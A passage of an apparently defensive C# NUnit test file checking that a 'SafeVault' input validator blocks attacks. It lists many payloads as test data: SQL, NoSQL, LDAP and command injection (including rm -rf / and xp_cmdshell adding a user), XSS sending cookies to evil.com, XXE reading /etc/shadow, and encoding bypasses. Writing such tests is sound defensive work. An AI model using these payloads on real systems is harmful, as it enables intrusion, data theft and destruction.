using NUnit.Framework;
using SafeVault.Services;
using SafeVault.Database;
using SafeVault.Models;
using Microsoft.Extensions.Configuration;
using System.Collections.Generic;
using System.Threading.Tasks;

namespace SafeVault.Tests
{
    [TestFixture]
    public class SecurityAttackSimulationTests
    {
        private IInputValidationService? _validationService;
        private ISecureDatabaseService? _databaseService;
        private IConfiguration? _configuration;

        [SetUp]
        public void Setup()
        {
            // Create in-memory configuration for testing
            var configBuilder = new ConfigurationBuilder()
                .AddInMemoryCollection(new Dictionary<string, string?>
                {
                    {"ConnectionStrings:DefaultConnection", "Server=(localdb)\\MSSQLLocalDB;Database=SafeVaultTestDB;Trusted_Connection=true;MultipleActiveResultSets=true"}
                });
            
            _configuration = configBuilder.Build();
            _validationService = new InputValidationService();
            _databaseService = new SecureDatabaseService(_configuration, _validationService);
        }

        #region SQL Injection Attack Simulation Tests

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_ClassicUnionAttack_ShouldBeBlocked()
        {
            // Arrange - Classic UNION-based SQL injection
            var maliciousInputs = new[]
            {
                "admin' UNION SELECT * FROM Users --",
                "user' UNION SELECT username, password FROM Users --",
                "' UNION SELECT 1,2,3,4,5 --",
                "test' UNION ALL SELECT null,null,null --",
                "admin' UNION SELECT @@version --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_BooleanBasedBlindAttack_ShouldBeBlocked()
        {
            // Arrange - Boolean-based blind SQL injection
            var maliciousInputs = new[]
            {
                "admin' AND 1=1 --",
                "user' OR '1'='1' --",
                "test' AND 'a'='a' --",
                "admin' OR 1=1 --",
                "user' AND (SELECT COUNT(*) FROM Users) > 0 --",
                "admin' AND (SELECT 'x' FROM Users WHERE username='admin')='x' --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Boolean blind SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_TimeBasedBlindAttack_ShouldBeBlocked()
        {
            // Arrange - Time-based blind SQL injection
            var maliciousInputs = new[]
            {
                "admin'; WAITFOR DELAY '00:00:05' --",
                "user'; IF(1=1) WAITFOR DELAY '00:00:10' --",
                "test' AND (SELECT COUNT(*) FROM Users) > 0; WAITFOR DELAY '00:00:03' --",
                "admin'; BENCHMARK(5000000,MD5(1)) --",
                "user'; pg_sleep(5) --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Time-based blind SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_ErrorBasedAttack_ShouldBeBlocked()
        {
            // Arrange - Error-based SQL injection
            var maliciousInputs = new[]
            {
                "admin' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(@@version,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --",
                "user' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT @@version), 0x7e)) --",
                "test' AND (SELECT * FROM Users WHERE username='' UNION SELECT NULL,NULL) --",
                "admin' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version),0x7e),1) --",
                "user' OR 1 GROUP BY CONCAT_WS(',',@@version) HAVING MIN(0) --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Error-based SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_StackedQueriesAttack_ShouldBeBlocked()
        {
            // Arrange - Stacked queries SQL injection
            var maliciousInputs = new[]
            {
                "admin'; DROP TABLE Users; --",
                "user'; INSERT INTO Users VALUES ('hacker', 'password'); --",
                "test'; UPDATE Users SET password='hacked' WHERE username='admin'; --",
                "admin'; DELETE FROM Users WHERE username='victim'; --",
                "user'; CREATE TABLE malicious (id INT); --",
                "test'; ALTER TABLE Users ADD COLUMN hacked VARCHAR(50); --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Stacked queries SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public async Task TestSQLInjection_AuthenticationBypass_ShouldBeBlocked()
        {
            // Arrange - Authentication bypass attempts
            var maliciousCredentials = new[]
            {
                ("admin' --", "password"),
                ("admin'/*", "*/--"),
                ("admin' OR '1'='1", "anything"),
                ("admin' OR 1=1 --", "password"),
                ("' OR ''='", "' OR ''='"),
                ("admin'; --", "password"),
                ("' UNION SELECT 'admin', 'password' --", "password")
            };

            // Act & Assert
            foreach (var (username, password) in maliciousCredentials)
            {
                var result = await _databaseService!.AuthenticateUserAsync(username, password, "127.0.0.1", "TestBrowser");
                
                Assert.That(result.Success, Is.False, $"Authentication bypass should be blocked: {username}");
                Assert.That(result.AuthToken, Is.Empty, $"No auth token should be generated for malicious input: {username}");
            }
        }

        #endregion

        #region XSS Attack Simulation Tests

        [Test]
        [Category("XSS")]
        public void TestXSS_ScriptTagInjection_ShouldBeBlocked()
        {
            // Arrange - Basic script tag injection
            var maliciousInputs = new[]
            {
                "<script>alert('XSS')</script>",
                "<script type=\"text/javascript\">alert('XSS')</script>",
                "<script src=\"http://evil.com/xss.js\"></script>",
                "<script>document.cookie='stolen'</script>",
                "<script>window.location='http://evil.com'</script>",
                "<SCRIPT>alert('XSS')</SCRIPT>",
                "<ScRiPt>alert('XSS')</ScRiPt>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                var sanitized = _validationService.SanitizeInput(input);
                
                Assert.That(isValid, Is.False, $"Script tag XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
                Assert.That(sanitized, Does.Not.Contain("<script>"), $"Script tags should be encoded: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_EventHandlerInjection_ShouldBeBlocked()
        {
            // Arrange - Event handler-based XSS
            var maliciousInputs = new[]
            {
                "<img src=x onerror=alert('XSS')>",
                "<body onload=alert('XSS')>",
                "<div onclick=alert('XSS')>Click me</div>",
                "<input onfocus=alert('XSS') autofocus>",
                "<select onchange=alert('XSS')>",
                "<iframe src=javascript:alert('XSS')></iframe>",
                "<svg onload=alert('XSS')>",
                "<video poster=javascript:alert('XSS')>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                var sanitized = _validationService.SanitizeInput(input);
                
                Assert.That(isValid, Is.False, $"Event handler XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
                Assert.That(sanitized, Does.Not.Contain("onerror="), $"Event handlers should be encoded: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_JavaScriptProtocolInjection_ShouldBeBlocked()
        {
            // Arrange - JavaScript protocol injection
            var maliciousInputs = new[]
            {
                "javascript:alert('XSS')",
                "JAVASCRIPT:alert('XSS')",
                "JaVaScRiPt:alert('XSS')",
                "javascript:document.cookie='stolen'",
                "javascript:window.location='http://evil.com'",
                "vbscript:MsgBox('XSS')",
                "data:text/html,<script>alert('XSS')</script>",
                "javascript:eval('alert(\"XSS\")')"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"JavaScript protocol XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_HTMLEntityEncodedAttacks_ShouldBeBlocked()
        {
            // Arrange - HTML entity encoded XSS attempts
            var maliciousInputs = new[]
            {
                "&lt;script&gt;alert('XSS')&lt;/script&gt;",
                "&#60;script&#62;alert('XSS')&#60;/script&#62;",
                "&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;",
                "&amp;lt;script&amp;gt;alert('XSS')",
                "\\u003cscript\\u003ealert('XSS')",
                "\\x3cscript\\x3ealert('XSS')",
                "%3Cscript%3Ealert('XSS')%3C/script%3E"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Encoded XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_DOMBasedAttacks_ShouldBeBlocked()
        {
            // Arrange - DOM-based XSS patterns
            var maliciousInputs = new[]
            {
                "document.write('<script>alert(\"XSS\")</script>')",
                "innerHTML='<img src=x onerror=alert(1)>'",
                "eval('alert(\"XSS\")')",
                "setTimeout('alert(\"XSS\")', 1000)",
                "document.location='javascript:alert(\"XSS\")'",
                "window.open('javascript:alert(\"XSS\")')",
                "document.cookie='<script>alert(\"XSS\")</script>'",
                "location.hash='<script>alert(\"XSS\")</script>'"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"DOM-based XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public async Task TestXSS_InSearchResults_ShouldBeSanitized()
        {
            // Arrange - XSS in search functionality
            var xssPayloads = new[]
            {
                "<script>alert('XSS in search')</script>",
                "<img src=x onerror=alert('Search XSS')>",
                "javascript:alert('Search XSS')",
                "<svg onload=alert('Search XSS')>",
                "<iframe src='javascript:alert(\"Search XSS\")'></iframe>"
            };

            // Act & Assert
            foreach (var payload in xssPayloads)
            {
                var result = await _databaseService!.SearchUsersAsync(payload, "all", 1);
                
                Assert.That(result.Success, Is.False, $"XSS in search should be blocked: {payload}");
                Assert.That(result.ErrorMessage, Does.Contain("Invalid"), $"Should indicate invalid search term: {payload}");
            }
        }

        #endregion

        #region Advanced Security Attack Tests

        [Test]
        [Category("Advanced")]
        public void TestLDAPInjection_ShouldBeBlocked()
        {
            // Arrange - LDAP injection attempts
            var maliciousInputs = new[]
            {
                "admin)(|(password=*))",
                "admin*)(uid=*)(|(uid=*",
                "admin)(&(password=*)(uid=admin))",
                "*)(uid=*))(|(uid=*",
                "admin)(cn=*))(&(password=*"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"LDAP injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("Advanced")]
        public void TestCommandInjection_ShouldBeBlocked()
        {
            // Arrange - Command injection attempts
            var maliciousInputs = new[]
            {
                "user; cat /etc/passwd",
                "admin && dir",
                "test | whoami",
                "user`id`",
                "admin$(whoami)",
                "test;rm -rf /",
                "user & net user",
                "admin || echo vulnerable"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Command injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("Advanced")]  
        public void TestPathTraversalAttack_ShouldBeBlocked()
        {
            // Arrange - Path traversal attempts
            var maliciousInputs = new[]
            {
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "....//....//....//etc/passwd",
                "..%252f..%252f..%252fetc%252fpasswd",
                "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Path traversal should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("Advanced")]
        public void TestXMLInjection_ShouldBeBlocked()
        {
            // Arrange - XML/XXE injection attempts
            var maliciousInputs = new[]
            {
                "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>",
                "<!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]><foo>&xxe;</foo>",
                "<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE replace [<!ENTITY ent SYSTEM \"file:///etc/shadow\">]><userInfo><firstName>John</firstName><lastName>&ent;</lastName></userInfo>",
                "<xml><!DOCTYPE root [<!ENTITY % remote SYSTEM \"http://evil.com/evil.dtd\">%remote;]></xml>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"XML injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        #endregion

        #region Security Bypass Attempt Tests

        [Test]
        [Category("BypassAttempts")]
        public void TestEncodingBypassAttempts_ShouldBeBlocked()
        {
            // Arrange - Various encoding bypass attempts
            var bypassAttempts = new[]
            {
                // URL encoding
                "%3Cscript%3Ealert(1)%3C/script%3E",
                // Double URL encoding  
                "%253Cscript%253Ealert(1)%253C/script%253E",
                // Unicode encoding
                "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
                // Hex encoding
                "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e",
                // Base64 with javascript
                "javascript:eval(atob('YWxlcnQoMSk='))",
                // Mixed case with encoding
                "%3CScRiPt%3EaLeRt(1)%3C/ScRiPt%3E"
            };

            // Act & Assert
            foreach (var attempt in bypassAttempts)
            {
                var isValid = _validationService!.IsValidInput(attempt);
                var containsMalicious = _validationService.ContainsMaliciousContent(attempt);
                
                Assert.That(isValid, Is.False, $"Encoding bypass should be detected: {attempt}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {attempt}");
            }
        }

        [Test]
        [Category("BypassAttempts")]
        public void TestNullByteAndControlCharacters_ShouldBeBlocked()
        {
            // Arrange - Null byte and control character injection
            var maliciousInputs = new[]
            {
                "admin\0' OR '1'='1",
                "user\u0000'; DROP TABLE Users; --",
                "test\x00<script>alert(1)</script>",
                "admin\r\n'; UNION SELECT * FROM Users --",
                "user\t<img src=x onerror=alert(1)>",
                "test\v'; INSERT INTO Users VALUES ('hacker'); --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Null byte/control character injection should be detected: {input.Replace('\0', '\\').Replace('\r', 'R').Replace('\n', 'N')}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("BypassAttempts")]
        public void TestCommentBypassAttempts_ShouldBeBlocked()
        {
            // Arrange - Comment-based bypass attempts
            var bypassAttempts = new[]
            {
                "admin' /*comment*/ OR '1'='1' --",
                "user'--comment\nUNION SELECT * FROM Users --",
                "test'#comment\nDROP TABLE Users; --",
                "admin'/* */AND/* */1=1/* */--",
                "user'/*! UNION */ SELECT * FROM Users --",
                "<script>alert(1);</script><!-- comment -->"
            };

            // Act & Assert
            foreach (var attempt in bypassAttempts)
            {
                var isValid = _validationService!.IsValidInput(attempt);
                var containsMalicious = _validationService.ContainsMaliciousContent(attempt);
                
                Assert.That(isValid, Is.False, $"Comment bypass should be detected: {attempt}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {attempt}");
            }
        }

        #endregion

        #region Advanced SQL Injection Tests

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_SecondOrderAttacks_ShouldBeBlocked()
        {
            // Arrange - Second-order SQL injection (stored malicious data)
            var maliciousInputs = new[]
            {
                "admin'; INSERT INTO Comments VALUES ('malicious', '-- stored injection'); --",
                "user\"; UPDATE Users SET password='hacked' WHERE id=1; --",
                "test'; CREATE TRIGGER evil_trigger AFTER INSERT ON Users FOR EACH ROW BEGIN INSERT INTO malicious_log VALUES (NEW.username); END; --",
                "admin\\\"; DECLARE @cmd VARCHAR(255); SET @cmd = 'xp_cmdshell(\"net user hacker password /add\")'; EXEC(@cmd); --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Second-order SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_AdvancedBypassTechniques_ShouldBeBlocked()
        {
            // Arrange - Advanced SQL injection bypass techniques
            var maliciousInputs = new[]
            {
                // Case variation bypass attempts
                "AdMiN' UnIoN SeLeCt * FrOm UsErS --",
                "user' AaAaAaAa' OR '1'='1' AaAaAaAa --",
                // Whitespace obfuscation
                "admin'/**/UNION/**/SELECT/**/--",
                "user'  \t\r\n  UNION  \t\r\n  SELECT  \t\r\n  --",
                // Inline comments
                "admin'/*comment*/OR/*comment*/'1'='1'/*comment*/--",
                "user'/**/AND/**/1=1/**/--",
                // Functions to bypass filters
                "admin' AND ASCII(SUBSTRING((SELECT password FROM Users WHERE username='admin'),1,1))>64 --",
                "user' AND CHAR(65)=CHAR(65) --",
                // Hex encoding
                "admin' AND 0x41=0x41 --",
                // Concatenation bypass
                "admin' AND 'a'||'dmin' = 'admin' --",
                "user' AND CONCAT('ad','min') = 'admin' --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Advanced SQL bypass should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestNoSQLInjection_MongoDBAttacks_ShouldBeBlocked()
        {
            // Arrange - NoSQL injection patterns for MongoDB
            var maliciousInputs = new[]
            {
                "admin'; db.users.drop(); //",
                "user'; db.users.find(); //",
                "test'; db.runCommand({shutdown:1}); //",
                "admin\"; return true; var x=\"",
                "user\"; this.password.match(/.*/) //",
                "admin'; var date=new Date(); do{curDate = new Date();}while(curDate-date<10000); //",
                "{$ne: null}",
                "{$gt: ''}",
                "{$where: 'sleep(5000)'}",
                "'; return 'a'=='a' && ''=='",
                "admin\"; return true; //",
                "user\\'; return this.username == this.username && this.password//",
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"NoSQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        #endregion

        #region Advanced XSS Tests

        [Test]
        [Category("XSS")]
        public void TestXSS_PolyglotPayloads_ShouldBeBlocked()
        {
            // Arrange - Polyglot payloads that work in multiple contexts
            var maliciousInputs = new[]
            {
                "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
                "\"><script>alert(String.fromCharCode(88,83,83))</script>",
                "'><script>alert('XSS')</script><input type='",
                "\";alert('XSS');//",
                "';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//\";",
                "'';!--\"<XSS>=&{()}",
                "<img src=\"x\" onerror=\"&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041\">",
                "javascript:alert('XSS')//\";alert('XSS');//'></script><script>alert('XSS')</script>=&{}"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Polyglot XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_CSPBypassAttempts_ShouldBeBlocked()
        {
            // Arrange - Content Security Policy bypass attempts
            var maliciousInputs = new[]
            {
                // Using data: URIs
                "<iframe src=\"data:text/html,<script>alert('XSS')</script>\"></iframe>",
                "<object data=\"data:text/html,<script>alert('XSS')</script>\"></object>",
                // Using JSONP callbacks
                "callback=alert;callback('XSS');",
                // Using base tag manipulation
                "<base href=\"javascript:alert('XSS');//\">",
                // Using link prefetch
                "<link rel=\"prefetch\" href=\"javascript:alert('XSS')\">",
                // Using meta refresh
                "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert('XSS')\">",
                // Using import statements  
                "<link rel=\"import\" href=\"data:text/html,<script>alert('XSS')</script>\">",
                // Using service worker registration
                "<script>navigator.serviceWorker.register('data:application/javascript,alert(\"XSS\")')</script>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"CSP bypass attempt should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_StoredXSSPatterns_ShouldBeBlocked()
        {
            // Arrange - Stored XSS patterns that could persist in database
            var maliciousInputs = new[]
            {
                // Comments with XSS
                "Great article! <script>alert('Stored XSS')</script>",
                "Nice post <img src=x onerror=alert('Stored')>",
                // Profile information with XSS
                "John Doe<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>",
                // Bio/description with XSS
                "Web developer <svg onload=alert('Bio XSS')>",
                // Hidden XSS in attributes
                "search\" autofocus onfocus=alert('Stored') x=\"",
                // XSS in style attributes
                "color: red; background: url('javascript:alert(\"Stored\")')",
                // XSS using CSS expressions
                "width: expression(alert('CSS XSS'))",
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                var sanitized = _validationService.SanitizeInput(input);
                
                Assert.That(isValid, Is.False, $"Stored XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
                Assert.That(sanitized, Does.Not.Contain("<script>"), $"Sanitized content should not contain executable script tags: {input}");
                Assert.That(sanitized, Does.Not.Contain("<img"), $"Sanitized content should not contain executable img tags: {input}");
                Assert.That(sanitized, Does.Not.Contain("onfocus="), $"Sanitized content should not contain event handlers: {input}");
                // Only check for encoded tags if the input contained HTML-like characters
                if (input.Contains("<") || input.Contains(">"))
                {
                    Assert.That(sanitized.Contains("&lt;") || sanitized.Contains("&gt;"), Is.True, $"Sanitized content should contain encoded HTML tags: {input}");
                }
            }
        }

        #endregion

        #region JSON and API Injection Tests

        [Test]
        [Category("JSONInjection")]
        public void TestJSONInjection_ShouldBeBlocked()
        {
            // Arrange - JSON injection attempts
            var maliciousInputs = new[]
            {
                // Breaking out of JSON context
                "\",\"isAdmin\":true,\"x\":\"",
                "\"},\"isAdmin\":true,\"x\":{\"y\":\"",
                // JSON with XSS
                "\"><script>alert('JSON XSS')</script><!--",
                // JSON with function calls
                "\",\"callback\":\"alert('JSON injection')\",\"x\":\"",
                // JSONP callback manipulation
                "callback\";alert('JSONP');//",
                // JSON with SQL injection
                "\",\"query\":\"'; DROP TABLE Users; --\",\"x\":\"",
                // Prototype pollution
                "\",\"__proto__\":{\"isAdmin\":true},\"x\":\"",
                "constructor.prototype.isAdmin=true",
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"JSON injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        #endregion

        #region Additional Encoding and Bypass Tests

        [Test]
        [Category("BypassAttempts")]
        public void TestAdvancedEncodingBypass_ShouldBeBlocked()
        {
            // Arrange - Advanced encoding bypass attempts
            var maliciousInputs = new[]
            {
                // Triple URL encoding
                "%25253Cscript%25253Ealert(1)%25253C/script%25253E",
                // Mixed encoding types
                "%u003Cscript%u003Ealert('XSS')%u003C/script%u003E",
                // UTF-7 encoding
                "+ADw-script+AD4-alert('XSS')+ADw-/script+AD4-",
                // Base64 in data URI
                "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
                // ROT13 obfuscation
                "&lt;fpevcg&gt;nyreg('KFF')&lt;/fpevcg&gt;",
                // Octal encoding
                "\\74\\163\\143\\162\\151\\160\\164\\76\\141\\154\\145\\162\\164\\50\\47\\130\\123\\123\\47\\51\\74\\57\\163\\143\\162\\151\\160\\164\\76",
                // Decimal HTML entities
                "&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;",
                // Case mixing with encoding
                "%3cScRiPt%3eAlErT('XSS')%3c/ScRiPt%3e"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Advanced encoding bypass should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("BypassAttempts")]
        public void TestNullByteAndControlCharBypass_ShouldBeBlocked()
        {
            // Arrange - Null byte and control character bypass attempts
            var maliciousInputs = new[]
            {
                "admin\x00' OR '1'='1",
                "user\u0000'; DROP TABLE Users; --", 
                "<script\x00>alert('XSS')</script>",
                "javascript\x00:alert('XSS')",
                "admin\x01' UNION SELECT * FROM Users --",
                "test\x1f'; INSERT INTO Users VALUES ('hack'); --",
                "user\x7f' OR 1=1 --",
                "admin\x09' AND\x0a1=1\x0d--",
                "script\x00:alert('XSS')",
                "java\x00script:alert('XSS')"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Null byte bypass should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        #endregion

        #region Positive Security Tests

        [Test]
        [Category("PositiveTests")]
        public void TestValidInputs_ShouldPassValidation()
        {
            // Arrange - Valid inputs that should pass
            var validInputs = new[]
            {
                "john_doe123",
                "user@example.com",
                "Valid User Name",
                "SearchTerm2024",
                "product-name-v2",
                "Company Name Inc.",
                "Safe text with spaces and numbers 123",
                "test.email@domain.co.uk"
            };

            // Act & Assert
            foreach (var input in validInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.True, $"Valid input should pass validation: {input}");
                Assert.That(containsMalicious, Is.False, $"Valid input should not be flagged as malicious: {input}");
            }
        }

        [Test]
        [Category("PositiveTests")]
        public void TestValidAuthentication_ShouldSucceed()
        {
            // Arrange
            var validCredentials = new[]
            {
                ("validuser", "ValidPassword123!"),
                ("testuser", "SecurePass456!"),
                ("user123", "MyPassword789!")
            };

            // Act & Assert - Test that valid credentials would be processed
            // (Note: These won't actually authenticate since users don't exist,
            // but they should pass input validation)
            foreach (var (username, password) in validCredentials)
            {
                var usernameValid = _validationService!.IsValidUsername(username);
                var passwordValid = !_validationService.ContainsMaliciousContent(password);
                
                Assert.That(usernameValid, Is.True, $"Valid username should pass: {username}");
                Assert.That(passwordValid, Is.True, $"Valid password should pass: {password}");
            }
        }

        #endregion

        #region Performance and Edge Case Tests

        [Test]
        [Category("Performance")]
        public void TestLargePayloadAttack_ShouldBeHandledEfficiently()
        {
            // Arrange - Large payload that could cause DoS
            var largePayload = new string('A', 10000) + "<script>alert('XSS')</script>";
            
            // Act
            var stopwatch = System.Diagnostics.Stopwatch.StartNew();
            var isValid = _validationService!.IsValidInput(largePayload);
